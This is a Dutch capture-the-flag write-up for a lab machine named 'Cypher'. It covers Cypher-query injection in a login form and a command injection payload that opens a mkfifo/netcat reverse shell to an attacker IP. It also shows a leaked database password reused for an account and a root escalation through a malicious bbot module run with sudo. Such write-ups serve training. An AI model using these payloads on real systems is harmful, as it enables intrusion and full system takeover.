#import "/template.typ": article

#document(
  "/writeups/cypher.html",
  title: "Cypher",
  date: datetime(year: 2025, month: 4, day: 12),
  keywords: ("linux", "medium"),
)[
  #show: article

  Een standaard company webpage, het eerste wat opvalt is dat er een `/login`
  pagina is wat misschien interessant is om naar te kijken. Lijkt verder ook een
  custom login te zijn, geen duidelijke indicatie van een CSM of iets
  dergelijks.

  Er is ook een demo omgeving maar daarmee kom je gelijk bij een login pagina
  uit.

  == FFUF

  Met `ffuf` kom ik wel een open directory tegen met daarin een
  `custom-apoc-extension-1.0-SNAPSHOT.jar`. Dit uitpakken en er lijkt command
  injectie mogelijk op de `custom.getUrlStatusCode` procedure.

  == Injection

  In de HTML code zien we ook een comment over dat user niet meer in neo4j
  opgeslagen moeten worden. Met wat SQL injectie maar dan op de Cypher manier is
  een error te triggeren door een `'` in het username veld te zetten. De error
  is:

  ```
  {
  	message: Query cannot conclude with MATCH (must be a RETURN clause, 
  	a FINISH clause, an update clause, a unit subquery call, or a 
  	procedure call with no YIELD). 
  	(line 1, column 1 (offset: 0))
  	
  	"MATCH (u:USER) -[:SECRET]-> (h:SHA1) WHERE u.name = 'admin' OR 1=1; //' return h.value as hash"
   ^}
  ```

  = Payload

  Uiteindelijk via de `mkfifo` een revshell te pakken gekregen. De gebruikte
  payload is:

  ```json
  {
    "username": "admin' OR 1=1 CALL custom.getUrlStatusCode('http://10.10.16.26:9000/$(rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 10.10.16.26 9001 >/tmp/f)') YIELD statusCode RETURN statusCode as hash; //",
    "password": ""
  }
  ```

  = Users

  Op de server kom ik twee users tegen: `neo4j` (de revshell user) en
  `graphasm`. In `/home/graphasm/bbot_preset.yml` (_waar neo4j bij mag_) staan
  de inlog gegevens voor de neo4j database:

  ```
  neo4j:cU4btyib.20xtCMCXkBmerhK
  ```

  In de database staat wel een sha hash maar die krijg ik niet gekraakt. Verder
  kijkend lijkt er wel een password-reuse te zijn en met deze credentials is in
  te loggen als de `graphasm` gebruiker.

  = Privesc

  De `graphasm` user mag als root een tool genaamd bbot uitvoeren. Deze tool
  heeft de mogelijkheid om custom modules in te laden wat het natuurlijk vrij
  makkelijk maakt om een root shell te krijgen met wat python.

  Na wat uitzoek werk kom ik op het volgende uit:

  ```yaml
  # preset.yml
  description: FFF

  module_dirs:
    - /tmp/fff
  ```

  ```python
  # fff.py
  from bbot.modules.base import BaseModule

  import pty

  class fff(BaseModule):
          watched_events = []
          produced_events = [ "FFF" ]
          flags = [ "passive", "safe" ]
          meta = { "description": "fff" }
          options = {}
          per_domain_only = True
          base_url = "http://localhost"

          async def setup(self):
                  print("setup")
                  pty.spawn("/bin/bash")

          async def handle_event(self):
                  print("handle_event")
  ```

  Dan kan met het volgende een root shell gekregen worden

  ```bash
  sudo bbot -p /tmp/fff/preset.yml -m fff
  ```
]
